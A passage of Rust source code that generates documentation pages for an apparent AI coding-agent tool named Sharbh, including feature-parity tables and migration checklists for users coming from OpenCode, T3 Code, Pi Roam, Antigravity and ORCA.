<tr><td>Live Stream &amp; Approvals</td><td>Polling / single-lane WS</td><td><code>0x00CE</code> push broker, <code>/api/v1/events/sse?protocol=v2</code> (<code>Bearer</code> + <code>Last-Event-ID</code>), <code>0x00CF</code> P-256 check, non-droppable <code>ApprovalReady</code> lane, <code>OSC 52</code> strip</td></tr>\
<tr><td>Media Preview</td><td>Unbounded downloads or WebViews</td><td><code>&lt;= 10 MiB</code> <code>0600</code> temp files (<code>ImageIO</code>/<code>PDFKit</code>/<code>AVKit</code>, <code>Coil 3</code>/<code>PdfRenderer</code>/<code>Media3</code>), wiped on <code>SuspendNow</code>/<code>DeviceRevoked</code></td></tr>\
<tr><td>Speed Budgets</td><td>High idle RSS and tab stutter</td><td><code>&lt; 100 ms</code> cold start, <code>&lt; 16 ms</code> session switch, <code>&lt; 8 ms</code> keystroke, <code>Dormant0Hz</code> <code>0</code> wakeups/min, <code>&lt;= 180 MiB</code> PSS</td></tr>\
<tr><td>Migration Bridge</td><td><code>opencode acp</code></td><td>Optional BYO-subscription ACP interop</td></tr>\
</tbody></table></div>\n\
<h2>Quick Migration Checklist</h2>\n\
<ol class=\"prose\">\
<li>Preview JSONC configs and custom agents safely: <code>srx import-opencode</code> (dry-run by default; add <code>--apply</code> to write <code>.srx/opencode-import.yaml</code>).</li>\
<li>Register provider credentials via OS keyring refs: <code>srx auth login openai --keyring-ref keychain://openai/default</code>.</li>\
<li>Verify cross-surface parity commands: <code>srx pins list</code>, <code>srx diff-comments list</code>, <code>srx voice check &quot;status&quot;</code>, <code>srx settings catalog</code>, <code>srx sessions fork</code>, <code>srx sessions interrupt</code>, and <code>srx sessions cancel-inbox</code>.</li>\
<li>Use TUI session controls with full tab-completion: <code>/resume</code>, <code>/rename</code>, <code>/unarchive</code>, <code>/find</code>, <code>/fork</code>, <code>/stats</code>, <code>/move</code>, <code>/delete</code>, <code>/import</code>, <code>/cancel-inbox</code>, <code>/stage-revert</code>, <code>/clear-revert</code>, <code>/commit-revert</code>, <code>/undo</code>, <code>/redo</code>, and live <code>/diff-comments resolve|reopen</code>.</li>\
<li>Use Desktop session titles, rename via <code>/rename</code>, archived session restore, snapshot export/import, session search, timeline find, persistent SQLite diff-comment resolve/reopen toggles, and live mobile Pair QR generation.</li>\
<li>Manage multi-host mobile profiles, inspect fork lineage, filter by repository, and switch or log out OS-keychain references (<code>keychain://...</code>) across Desktop, Web, iOS, and Android.</li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">Enterprise Security {}</a> <a class=\"btn\" href=\"{}\">Model Catalog {}</a></p>\n",
        resolver.href("/enterprise/"),
        icon("arrow-right"),
        resolver.href("/models/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/opencode/",
        "OpenCode Migration",
        "Side-by-side parity and security upgrade guide from OpenCode, Desktop, and Mobile to Sharbh.",
        &migrate_body,
    );

    let t3code_body = format!(
        "<h1>T3 Code Multi-Surface Control-Plane Parity</h1>\n\
<p class=\"lead\">Target <code>v0.1.0+</code> (Checkpoint <code>0J</code>, <code>FF-187</code>–<code>FF-194</code>): clean-room <code>Apache-2.0</code> pure-Rust T3 Code parity planned across Desktop, Web, Mobile, TUI, CLI, and 10-Foot TV.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Dimension</th><th>Desktop (GPUI)</th><th>Web (0 B JS SSR)</th><th>Mobile (iOS / Android)</th><th>TUI / CLI / TV</th></tr></thead><tbody>\
<tr><td><strong>Views</strong></td><td>Thread Hub, Checkpoints, Queue, Diffs, BYO Quota strip</td><td>Thread Hub, Checkpoints, Queue, BYO Quota strip</td><td>Provider-filtered Thread Hub, Checkpoints, Queue, Quota</td><td><code>/checkpoints</code>, <code>/queue</code>, read-only <code>/tv</code> wallboard</td></tr>\
<tr><td><strong>Workflows</strong></td><td>Create, Swap, Steer/Queue, Handoff, Checkpoint, Revert, Archive, Commit/Push/PR</td><td>Operator HTML POST forms for all thread &amp; worktree actions</td><td>Create, Swap, Steer/Queue, Handoff, Checkpoint, Revert, Archive, Commit/Push/PR</td><td><code>srx thread</code>, <code>/thread send</code>, <code>/handoff</code>, <code>/push</code>, <code>/pr</code></td></tr>\
<tr><td><strong>Lifecycle DX</strong></td><td><code>Cmd+K</code> Thread Hub &amp; Worktree commands</td><td>Loopback-bound control plane on <code>127.0.0.1:3773</code></td><td>LAN / opt-in <code>srx-relay</code> pairing</td><td><code>srx up</code>, <code>serve</code>, <code>status</code>, <code>connect --qr</code>, <code>import-t3</code></td></tr>\
<tr><td><strong>10/10 Settings</strong></td><td>Interactive chips persisted to <code>srxd</code></td><td>All 10 keys editable via zero-JS form (incl. port &amp; offset)</td><td>All 10 keys synced with tighten-only clamping</td><td><code>srx settings set</code> &amp; <code>/settings set</code></td></tr>\
<tr><td><strong>Security</strong></td><td>Fail-closed sandbox, <code>AirgapLocal</code> Push guard</td><td>RBAC <code>401</code>/<code>403</code>, zero browser storage, <code>0 B JS</code></td><td>Pending device approval, TV kiosk read-only guard</td><td>Trust-gated <code>t3.json</code> hooks &amp; <code>CMD_PAIR_APPROVE</code></td></tr>\
</tbody></table></div>\n\
<p><a class=\"btn\" href=\"{}\">Migrate from T3 Code {}</a> <a class=\"btn\" href=\"{}\">T3 Code Guide {}</a> <a class=\"btn\" href=\"{}\">JSON Schema {}</a> <a class=\"btn\" href=\"{}\">t3.json Schema {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/migrate/t3code/"),
        icon("arrow-right"),
        resolver.href("/docs/guides/t3code/"),
        icon("arrow-right"),
        resolver.href("/schema/t3code.json"),
        icon("arrow-right"),
        resolver.href("/schema/t3.json"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/t3code/",
        "T3 Code Parity",
        "Complete pure-Rust T3 Code parity matrix across Desktop, Web, Mobile, TUI, CLI, and 10-Foot TV.",
        &t3code_body,
    );

    let migrate_t3_body = format!(
        "<h1>Migrate from T3 Code (t3.codes)</h1>\n\
<p class=\"lead\">Keep your multi-agent Thread Hub workflows while moving from Electron and Node.js to pure Rust under <code>Apache-2.0</code>.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Area</th><th>T3 Code Stack</th><th>Sharbh Pure Rust (Checkpoint 0J)</th></tr></thead><tbody>\
<tr><td>Runtime &amp; Shell</td><td>Electron + Chromium + Node.js (<code>t3</code>)</td><td>Native GPUI desktop, Ratatui SSH TUI, <code>0 B JS</code> web, iOS, and Android</td></tr>\
<tr><td>Lifecycle CLI</td><td><code>t3 up</code>, <code>serve</code>, <code>status</code>, <code>connect</code></td><td><code>srx up --yes</code>, <code>serve</code>, <code>status</code>, <code>connect --qr</code>, <code>thread inspect</code>, <code>thread steer</code></td></tr>\
<tr><td>Env Overrides</td><td><code>T3CODE_PORT=3773</code>, <code>HOST</code>, <code>OFFSET</code>, <code>DEV_INSTANCE</code></td><td><code>SRX_PORT=3773</code>, <code>SRX_HOST</code>, <code>SRX_PORT_OFFSET</code>, <code>SRX_INSTANCE</code></td></tr>\
<tr><td>Repo Config</td><td>Unsandboxed <code>t3.json</code> lifecycle hooks</td><td>Fail-closed <code>srx import-t3 t3.json</code> (<code>worktreeSubmodules</code>, <code>worktreeSparsePatternsPath</code>, <code>ignoreRepositories</code>, and neutralized <code>worktreeLayout</code>/lifecycle hooks on untrusted repos)</td></tr>\
<tr><td>Remote Pairing</td><td>Hosted <code>T3 Connect</code> relay</td><td><code>AirgapLocal</code> default plus opt-in self-hosted <code>srx-relay</code> and mandatory device approval</td></tr>\
<tr><td>License</td><td><code>MIT</code></td><td>Clean-room <code>Apache-2.0</code> core (<code>ADR-0019</code>)</td></tr>\
</tbody></table></div>\n\
<h2>Quick Migration Checklist</h2>\n\
<ol class=\"prose\">\
<li>Preview your repo config safely: <code>srx import-t3 t3.json</code></li>\
<li>Start the loopback control plane: <code>srx up --yes --no-browser</code></li>\
<li>Inspect health, threads, and hints: <code>srx status</code></li>\
<li>Issue a pairing card and approve explicitly: <code>srx connect --qr</code> then <code>srx pair approve &lt;device_id&gt;</code></li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">T3 Code Parity {}</a> <a class=\"btn\" href=\"{}\">T3 Code Guide {}</a> <a class=\"btn\" href=\"{}\">t3.json Schema {}</a> <a class=\"btn\" href=\"{}\">Workflows {}</a> <a class=\"btn\" href=\"{}\">Settings &amp; Schema {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/t3code/"),
        icon("arrow-right"),
        resolver.href("/docs/guides/t3code/"),
        icon("arrow-right"),
        resolver.href("/schema/t3.json"),
        icon("arrow-right"),
        resolver.href("/workflows/"),
        icon("arrow-right"),
        resolver.href("/config/"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/t3code/",
        "T3 Code Migration",
        "Side-by-side parity, CLI mapping, fail-closed import, and security upgrade guide from T3 Code to Sharbh.",
        &migrate_t3_body,
    );

    let roam_body = format!(
        "<h1>Pi Roam Multi-Surface Parity (Checkpoint 0K)</h1>\n\
<p class=\"lead\">Clean-room <code>Apache-2.0</code> pure-Rust parity with Pi Roam across Desktop, <code>0 B JS</code> Web, native iOS and Android, SSH TUI, CLI, and read-only TV.</p>\n\
<figure class=\"card\"><svg viewBox=\"0 0 640 160\" role=\"img\" aria-label=\"Places and Things inheritance hierarchy\">\
<rect x=\"20\" y=\"20\" width=\"160\" height=\"44\" rx=\"8\" fill=\"none\" stroke=\"currentColor\"/>\
<text x=\"100\" y=\"47\" text-anchor=\"middle\" fill=\"currentColor\">Global Place</text>\
<line x1=\"180\" y1=\"42\" x2=\"240\" y2=\"42\" stroke=\"currentColor\"/>\
<rect x=\"240\" y=\"20\" width=\"170\" height=\"44\" rx=\"8\" fill=\"none\" stroke=\"currentColor\"/>\
<text x=\"325\" y=\"47\" text-anchor=\"middle\" fill=\"currentColor\">Project Place</text>\
<line x1=\"410\" y1=\"42\" x2=\"460\" y2=\"42\" stroke=\"currentColor\"/>\
<rect x=\"460\" y=\"20\" width=\"160\" height=\"44\" rx=\"8\" fill=\"none\" stroke=\"currentColor\"/>\
<text x=\"540\" y=\"47\" text-anchor=\"middle\" fill=\"currentColor\">Private / Session</text>\
<rect x=\"240\" y=\"96\" width=\"380\" height=\"44\" rx=\"8\" fill=\"none\" stroke=\"currentColor\"/>\
<text x=\"430\" y=\"123\" text-anchor=\"middle\" fill=\"currentColor\">Inherited Things (tighten-only on untrusted repos)</text>\
</svg><figcaption class=\"muted\">Zero JavaScript hierarchy diagram rendered with inline SVG.</figcaption></figure>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Dimension</th><th>Desktop (GPUI)</th><th>Web (0 B JS SSR)</th><th>Mobile (iOS / Android)</th><th>TUI / CLI / TV</th></tr></thead><tbody>\
<tr><td><strong>Views</strong></td><td>Home, Coding, Places/Things, Steps, 6-tab Info, Canvas, Widgets, <code>All Docs</code> &amp; built-in guides (<code>Plugins</code>, <code>Apps</code>, <code>Places</code>)</td><td><code>/roam</code>, <code>/places</code>, <code>/roam/docs</code> (<code>All Docs</code> + guides), <code>/inbox</code>, <code>/invites</code>, <code>/steps</code>, <code>/session-info</code>, <code>/canvas</code>, <code>/widgets</code>, <code>/search</code> (place scope)</td><td>Drawer, chip strip (<code>Chat..Terminal</code>), Widgets, built-in guides, <code>This Place</code> / <code>All Places</code> search</td><td><code>srx roam</code>, slash commands, read-only <code>/tv</code> KPIs</td></tr>\
<tr><td><strong>Workflows</strong></td><td>Chat Mode, Move Preview, <code>Show Archived</code> / <code>Restore</code>, Read Marks, <code>Stop -&gt; ReturnsDoc</code>, scrubbed Handoff, Inbox, Invites</td><td>Operator HTML POST forms (SVG Canvas tools, Check In/Out, <code>Show Archived</code> / <code>Restore</code>, Read Marks) with Observer <code>403</code></td><td>Place Move/<code>Show Archived</code>/<code>Restore</code>, Things/Widgets, Role Set, Presence, Read Marks, TV kiosk guard</td><td><code>srx roam place list --archived</code>, <code>srx import-roam</code>, <code>config-check --public-host</code></td></tr>\
<tr><td><strong>12 Settings</strong></td><td><code>Cmd+,</code> interactive chips persisted to <code>srxd</code></td><td>All 12 <code>roam_*</code> keys editable via zero-JS form</td><td>Persisted <code>Roam Settings</code> UI (<code>Start</code>, <code>Chat Mode</code>, <code>Show All Things</code>, <code>Detail 1..4</code>, <code>Zoom 75..175%</code>, <code>Place Inherit</code>, <code>Canvas Follow</code>, <code>A2A</code>, <code>Widgets Sandbox</code>, <code>Backup</code>) synced over frozen 8-symbol C-ABI</td><td><code>srx settings set --roam-*</code> &amp; <code>/settings set</code></td></tr>\
<tr><td><strong>Plugins &amp; Apps</strong></td><td>44 built-in plugins (6 required), <code>Opens with</code>, subtree move/archive, 12 UI slots</td><td><code>/roam/plugins</code> zero-JS table and toggle POST forms</td><td>Plugin rows synced via <code>/api/v1/roam/plugins</code></td><td><code>srx roam plugin</code>, <code>srx roam place</code>, <code>/plugins</code></td></tr>\
<tr><td><strong>Hosting</strong></td><td><code>AirgapLocal</code> default</td><td>Loopback + DNS-rebinding <code>Host</code> allowlist</td><td>Opt-in self-hosted <code>srx-relay</code></td><td>No hosted SaaS default</td></tr>\
</tbody></table></div>\n\
<p><a class=\"btn\" href=\"{}\">Migrate from Pi Roam {}</a> <a class=\"btn\" href=\"{}\">Roam Design Guide {}</a> <a class=\"btn\" href=\"{}\">JSON Schema {}</a> <a class=\"btn\" href=\"{}\">Plugin Schema {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/migrate/roam/"),
        icon("arrow-right"),
        resolver.href("/docs/guides/roam/"),
        icon("arrow-right"),
        resolver.href("/schema/roam.json"),
        icon("arrow-right"),
        resolver.href("/schema/roam-plugin.json"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/roam/",
        "Pi Roam Parity",
        "Complete clean-room pure-Rust Pi Roam parity across Desktop, 0 B JS Web, iOS, Android, TUI, CLI, and TV.",
        &roam_body,
    );

    let migrate_roam_body = format!(
        "<h1>Migrate from Pi Roam</h1>\n\
<p class=\"lead\">Keep Places, Things, Invites, Chat Mode, Canvas, Steps, and Unified Inbox while upgrading from Node.js/WebKit to pure Rust under <code>Apache-2.0</code>.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Area</th><th>Pi Roam Alpha</th><th>Sharbh Pure Rust (Checkpoint 0K)</th></tr></thead><tbody>\
<tr><td>Platforms</td><td>macOS alpha (WebKit); Windows/Linux/Mobile in dev</td><td>Native macOS/Linux/Windows GPUI, iOS, Android, <code>0 B JS</code> Web, SSH TUI, CLI, TV</td></tr>\
<tr><td>Config Import</td><td>JSONC configs &amp; <code>npm:</code> install scripts</td><td>Fail-closed <code>srx import-roam &lt;path&gt;</code> (zero script execution, secret scrub)</td></tr>\
<tr><td>Widgets</td><td>Arbitrary iframe JavaScript</td><td>Declarative <code>0 B JS</code> widgets with explicit download confirm</td></tr>\
<tr><td>Network &amp; Hosting</td><td>Optional hosted Radius SaaS</td><td><code>AirgapLocal</code> default + opt-in self-hosted <code>srx-relay</code> + <code>Host</code> allowlist</td></tr>\
<tr><td>Vault &amp; ABI</td><td>Unencrypted Windows vault key</td><td>Encrypted sovereign vault + frozen 8-symbol C-ABI</td></tr>\
</tbody></table></div>\n\
<h2>Quick Migration Checklist</h2>\n\
<ol class=\"prose\">\
<li>Preview import safely: <code>srx import-roam ~/.pi/roam</code></li>\
<li>Validate public host allowlist: <code>srx roam config-check --public-host roam.example.com</code></li>\
<li>Check daemon paths and instances: <code>srx roam paths</code> and <code>srx roam list</code></li>\
<li>Walk through onboarding: <code>srx roam onboard</code></li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">Pi Roam Parity {}</a> <a class=\"btn\" href=\"{}\">Roam Design Guide {}</a> <a class=\"btn\" href=\"{}\">JSON Schema {}</a> <a class=\"btn\" href=\"{}\">Plugin Schema {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/roam/"),
        icon("arrow-right"),
        resolver.href("/docs/guides/roam/"),
        icon("arrow-right"),
        resolver.href("/schema/roam.json"),
        icon("arrow-right"),
        resolver.href("/schema/roam-plugin.json"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/roam/",
        "Pi Roam Migration",
        "Fail-closed migration guide and security upgrades from Pi Roam to Sharbh.",
        &migrate_roam_body,
    );

    let antigravity_body = format!(
        "<h1>Antigravity ADE, IDE, CLI, Web &amp; Mobile Parity</h1>\n\
<p class=\"lead\">Sharbh implements the full Antigravity experience in pure Rust across Desktop, Web, iOS, Android, TUI, and CLI under <code>Apache-2.0</code>.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Capability</th><th>Desktop (GPUI)</th><th>Web (0 B JS SSR)</th><th>Mobile (iOS/Android)</th><th>TUI / CLI</th></tr></thead><tbody>\
<tr><td><strong>Auxiliary Pane</strong></td><td>Subagents, Schedules, Artifacts, Diffs, Terminals</td><td>Subagents &amp; Schedules forms</td><td>ADE tab segmented views</td><td><code>/aux</code> overlay, <code>srx agents</code></td></tr>\
<tr><td><strong>12 Slash Workflows</strong></td><td><code>/plan</code>..<code>/ask</code> cards &amp; typeahead</td><td>Workflow launcher form</td><td>12 workflow chips</td><td><code>srx workflows list|run</code></td></tr>\
<tr><td><strong>5-Category @ Mentions</strong></td><td><code>@file</code>, <code>@conv:</code>, <code>@term:</code>, <code>@rule:</code>, <code>@mcp:</code></td><td>Context reference input</td><td>Chat context chips</td><td>TUI <code>@</code> picker</td></tr>\
<tr><td><strong>Interactive AskQuestion</strong></td><td>Single &amp; multi-select card</td><td>Inline decision panel</td><td>Decision card model</td><td>TUI AskQuestion overlay</td></tr>\
<tr><td><strong>IDE Modalities</strong></td><td>Tab, Supercomplete, Jump, Import, <code>Cmd+I</code>, Code Lenses, Auto-Fix</td><td>Syntax view &amp; diff review</td><td>Hash-anchored diff comments</td><td><code>srx acp</code> protocol</td></tr>\
<tr><td><strong>Isolated Browser</strong></td><td><code>@eN</code> snapshots + OS browser handoff (<code>srx-webview</code> in <code>v0.2.0</code>)</td><td>Navigate, History, Resize, Close &amp; Snapshot forms</td><td>Vault-blocked navigate, resize, history &amp; close guards</td><td><code>srx browser</code>, TUI <code>/browser</code></td></tr>\
<tr><td><strong>Media &amp; PDF Worker</strong></td><td><code>hayro</code> pure-Rust PDF + <code>resvg</code> SVG canvas with zoom &amp; PDF paging</td><td>0 B JS worker preview form (<code>POST /workspace/daemon/media/preview</code>)</td><td>Confined media preview request builder</td><td><code>srx media</code>, TUI <code>/media</code></td></tr>\
<tr><td><strong>Design Mode (A/G/D)</strong></td><td>Live <code>A</code>/<code>G</code>/<code>D</code> overlay chips &amp; <code>/design</code> sourcemap</td><td>0 B JS overlay &amp; sourcemap forms</td><td><code>MobileDesignOverlayState</code> &amp; guards</td><td><code>srx design</code>, TUI <code>/design</code></td></tr>\
<tr><td><strong>Settings &amp; Usage</strong></td><td>Global/Project scope, <code>work_mode</code>, tab-mute, allowlists, usage card</td><td>Persisted ADE settings form</td><td>Tighten-only settings &amp; usage</td><td><code>srx settings show|set</code></td></tr>\
</tbody></table></div>\n\
<h2>ACP v2 JSON-RPC Reference (37 Methods)</h2>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Group</th><th>Methods</th></tr></thead><tbody>\
<tr><td>Session</td><td><code>initialize</code>, <code>session/new</code>, <code>session/prompt</code>, <code>session/set_mode</code>, <code>session/set_model</code>, <code>session/list</code>, <code>session/fork</code>, <code>session/cancel</code></td></tr>\
<tr><td>Settings</td><td><code>settings/get</code>, <code>settings/update</code></td></tr>\
<tr><td>Subagents</td><td><code>subagent/list</code>, <code>subagent/spawn</code>, <code>subagent/message</code>, <code>subagent/kill</code></td></tr>\
<tr><td>Schedules</td><td><code>schedule/list</code>, <code>schedule/create</code>, <code>schedule/toggle</code>, <code>schedule/run_now</code>, <code>schedule/delete</code></td></tr>\
<tr><td>Customizations &amp; /learn</td><td><code>customization/list</code>, <code>learn/draft</code>, <code>learn/apply</code></td></tr>\
<tr><td>Browser</td><td><code>browser/open</code>, <code>browser/navigate</code>, <code>browser/snapshot</code>, <code>browser/act</code>, <code>browser/add_to_chat</code>, <code>browser/logs</code>, <code>browser/resize</code>, <code>browser/input</code>, <code>browser/history</code>, <code>browser/close</code></td></tr>\
<tr><td>Design Mode</td><td><code>design/overlay</code>, <code>design/sourcemap</code></td></tr>\
<tr><td>Media Worker</td><td><code>media/stat</code>, <code>media/preview</code></td></tr>\
<tr><td>Usage</td><td><code>usage/get</code></td></tr>\
</tbody></table></div>\n\
<h2>CLI Quick Reference</h2>\n\
<pre><code>srx import-antigravity --workspace . --apply\n\
srx workflows list\n\
srx settings show --json\n\
srx settings set --work-mode knowledge_work --browser-tab-muted true\n\
srx agents spawn --type-name research --role &quot;Auditor&quot; --prompt &quot;Inspect auth&quot;\n\
srx learn draft --kind rule --slug team-note --title &quot;Team Note&quot; --body &quot;Keep checks green.&quot;\n\
srx schedule create --cron &quot;0 * * * *&quot; --prompt &quot;Run checks&quot;\n\
srx browser open --profile default\n\
srx media preview docs/spec.pdf --page 0\n\
srx design overlay --toggle A\n\
srx usage --json\n\
srx acp --state-dir ~/.srx</code></pre>\n\
<p><a class=\"btn\" href=\"{}\">Migrate from Antigravity {}</a> <a class=\"btn\" href=\"{}\">Customizations Guide {}</a> <a class=\"btn\" href=\"{}\">Workflows {}</a></p>\n",
        resolver.href("/migrate/antigravity/"),
        icon("arrow-right"),
        resolver.href("/customizations/"),
        icon("arrow-right"),
        resolver.href("/workflows/"),
        icon("arrow-right"),
    );
    insert(
        "/antigravity/",
        "Antigravity Parity",
        "Complete pure-Rust parity matrix across Desktop, Web, Mobile, TUI, and CLI.",
        &antigravity_body,
    );

    let migrate_ag_body = format!(
        "<h1>Migrate from Google Antigravity</h1>\n\
<p class=\"lead\">Keep your rules, skills, plugins, hooks, MCP configs, and workflows while replacing Electron and VS Code stacks with pure Rust.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Area</th><th>Antigravity Stack</th><th>Sharbh Pure Rust</th></tr></thead><tbody>\
<tr><td>Desktop Runtime</td><td>Electron App 2.0 + Chromium</td><td>Native GPUI (<code>srx-ui</code>, zero <code>libwebkit</code>)</td></tr>\
<tr><td>Daemon</td><td>Node/Python background host</td><td><code>srxd</code> (<code>&lt;50 MiB</code> idle RSS target)</td></tr>\
<tr><td>CLI</td><td><code>agy</code></td><td><code>srx</code> (<code>srx import-antigravity</code>, <code>srx workflows</code>, <code>srx settings</code>)</td></tr>\
<tr><td>Browser Worker</td><td>Bundled Chromium</td><td><code>@eN</code> snapshots + OS browser handoff in <code>v0.1.0</code>; out-of-process <code>srx-webview</code> in <code>v0.2.0</code> (vault domains blocked)</td></tr>\
<tr><td>Customizations</td><td><code>.agents/</code>, <code>GEMINI.md</code>, <code>mcp_config.json</code></td><td>Native discovery with canonical deduplication</td></tr>\
<tr><td>Untrusted Repos</td><td>Manual review</td><td>Fail-closed tighten-only policy clamping</td></tr>\
</tbody></table></div>\n\
<h2>Quick Import Steps</h2>\n\
<ol class=\"prose\">\
<li>Preview your existing config safely: <code>srx import-antigravity --workspace .</code></li>\
<li>Apply mapped settings to <code>srxd</code>: <code>srx import-antigravity --workspace . --apply</code></li>\
<li>List all 12 built-in workflows: <code>srx workflows list</code></li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">Antigravity Parity {}</a> <a class=\"btn\" href=\"{}\">Customizations {}</a></p>\n",
        resolver.href("/antigravity/"),
        icon("arrow-right"),
        resolver.href("/customizations/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/antigravity/",
        "Antigravity Migration",
        "Pure-Rust migration guide from Google Antigravity App, IDE, and agy CLI to Sharbh.",
        &migrate_ag_body,
    );

    let customizations_body = format!(
        "<h1>Customizations: Rules, Skills, Plugins, Hooks &amp; MCP</h1>\n\
<p class=\"lead\">One canonical 5-tier discovery hierarchy governs every surface with progressive disclosure and zero symlink traversal.</p>\n\
<h2>5-Tier Loading Precedence</h2>\n\
<ol class=\"prose\">\
<li><strong>Workspace Project</strong>: <code>.agents/</code> (and <code>.agent/</code>, <code>_agents/</code>, <code>_agent/</code>), <code>AGENTS.md</code>, <code>GEMINI.md</code>.</li>\
<li><strong>Declared Workspace Configs</strong>: <code>rules.json</code>, <code>skills.json</code>, <code>plugins.json</code>.</li>\
<li><strong>Global Discovery</strong>: <code>~/.srx/</code> and <code>~/.gemini/config/</code>.</li>\
<li><strong>Built-In Skills</strong>: Default workflows mounted by name.</li>\
<li><strong>Global Declared Configs</strong>: Explicit machine-local manifests.</li>\
</ol>\n\
<h2>Trigger Modes &amp; Lifecycle Hooks</h2>\n\
<p class=\"prose\">Rules support <code>always_on</code>, <code>model_decision</code>, <code>glob</code>, and <code>manual</code> triggers. Hooks in <code>hooks.yaml</code> or <code>hooks.json</code> register <code>PreToolUse</code>, <code>PostToolUse</code>, <code>SessionStart</code>, <code>SessionEnd</code>, <code>Stop</code>, <code>UserPromptSubmit</code>, and <code>PreCompact</code> events. All <code>/learn</code> writes require SHA-256 digest confirmation.</p>\n\
<h2>Workspace File Examples</h2>\n\
<h3><code>.agents/rules/example.md</code></h3>\n\
<pre><code>---\ntrigger: always_on\n---\nKeep checks green and avoid unwrap in production code.</code></pre>\n\
<h3><code>.agents/skills/example/SKILL.md</code></h3>\n\
<pre><code>---\nname: verify\ndescription: Run workspace checks.\n---\nRun cargo test and cargo clippy before each commit.</code></pre>\n\
<h3><code>.agents/hooks.yaml</code></h3>\n\
<pre><code>hooks:\n  PreToolUse:\n    - command: srx audit verify</code></pre>\n\
<h3><code>mcp_config.json</code></h3>\n\
<pre><code>{{ \"mcpServers\": {{ \"docs\": {{ \"command\": \"srx-mcp\", \"args\": [\"--stdio\"] }} }} }}</code></pre>\n\
<h2>JSON Schemas</h2>\n\
<p class=\"prose\"><a href=\"{}\"><code>/schema/antigravity-settings.json</code></a> &middot; <a href=\"{}\"><code>/schema/customizations.json</code></a> &middot; <a href=\"{}\"><code>/schema/hooks.json</code></a></p>\n",
        resolver.href("/schema/antigravity-settings.json"),
        resolver.href("/schema/customizations.json"),
        resolver.href("/schema/hooks.json"),
    );
    insert(
        "/customizations/",
        "Customizations",
        "Rules, skills, plugins, lifecycle hooks, sidecars, MCP servers, and digest-confirmed /learn.",
        &customizations_body,
    );

    let migrate_orca_body = format!(
        "<h1>Migrate from ORCA</h1>\n\
<p class=\"lead\">Keep multi-worktree orchestration, terminals, browser previews, and mobile control while moving to pure Rust under <code>Apache-2.0</code>.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Area</th><th>ORCA Stack</th><th>Sharbh Pure Rust</th></tr></thead><tbody>\
<tr><td>Runtime &amp; Shell</td><td>Electron + Chromium + Node.js desktop wrapper</td><td>Native GPUI desktop (<code>Cmd+K</code> Orca palette with <code>Orca: Start Run</code>, <code>Orca: Create Task</code>, and <code>Orca: Create Decision Gate</code>, rail <code>CoW</code> button, inline <code>Start Run</code> chip and <code>Stop</code>/<code>Resume</code>/<code>Complete</code> run controls, inline Task/Gate/Mailbox composers, live <code>Orca Tasks</code>, <code>Orca Gates</code>, and <code>Orca Workers</code> panels, and passive <code>orca.yaml</code> preview), Ratatui TUI (<code>/orca</code>, <code>/run-create</code>, <code>/runs</code>, <code>/run-update</code>, <code>/run-stop</code>, <code>/run-resume</code>, <code>/run-complete</code>, <code>/wt-create --cow</code>, <code>/wt-list</code>, <code>/task-create</code>, <code>/task-update</code>, <code>/tasks</code>, <code>/worker-start</code>, <code>/worker-done</code>, <code>/worker-list</code>, <code>/gate-create</code>, <code>/gate-resolve</code>, <code>/inbox --mark-read</code>, <code>/inbox-send</code>, <code>/skills</code>, <code>/import-orca</code>), <code>0 B JS</code> web forms (Operator <code>/workspace/daemon/{{worktree/create,run,task/create,task/update,worker/start,worker/done,inbox/send,inbox/check,gate/create}}</code>, <code>GET /api/v1/daemon/workers</code>, live <code>Orca Tasks</code> and <code>Orca Workers</code> panels, <code>Stop</code>/<code>Resume</code>/<code>Complete</code> run controls, and read-only KioskViewer <code>inbox/check</code> + <code>/workspace/orca/preview</code>), iOS, Android, read-only TV, and CLI (<code>srx run stop|resume|complete</code>); <code>Pending</code> tasks omit dispatch controls until DAG dependencies complete</td></tr>\
<tr><td>Worktrees &amp; PTYs</td><td>Worktree panes and terminal deck</td><td>CoW Git worktrees (<code>srx worktree create &lt;slug&gt; --cow</code>, GPUI rail <code>CoW</code>, web <code>cow_seed</code>, committed-<code>HEAD</code> <code>.worktreeinclude</code> secret filter, <code>.gitmodules</code> fallback, and non-forced <code>worktree remove</code> guard for active runs and dispatches), multi-PTY <code>alacritty_terminal</code> deck, and session fork</td></tr>\
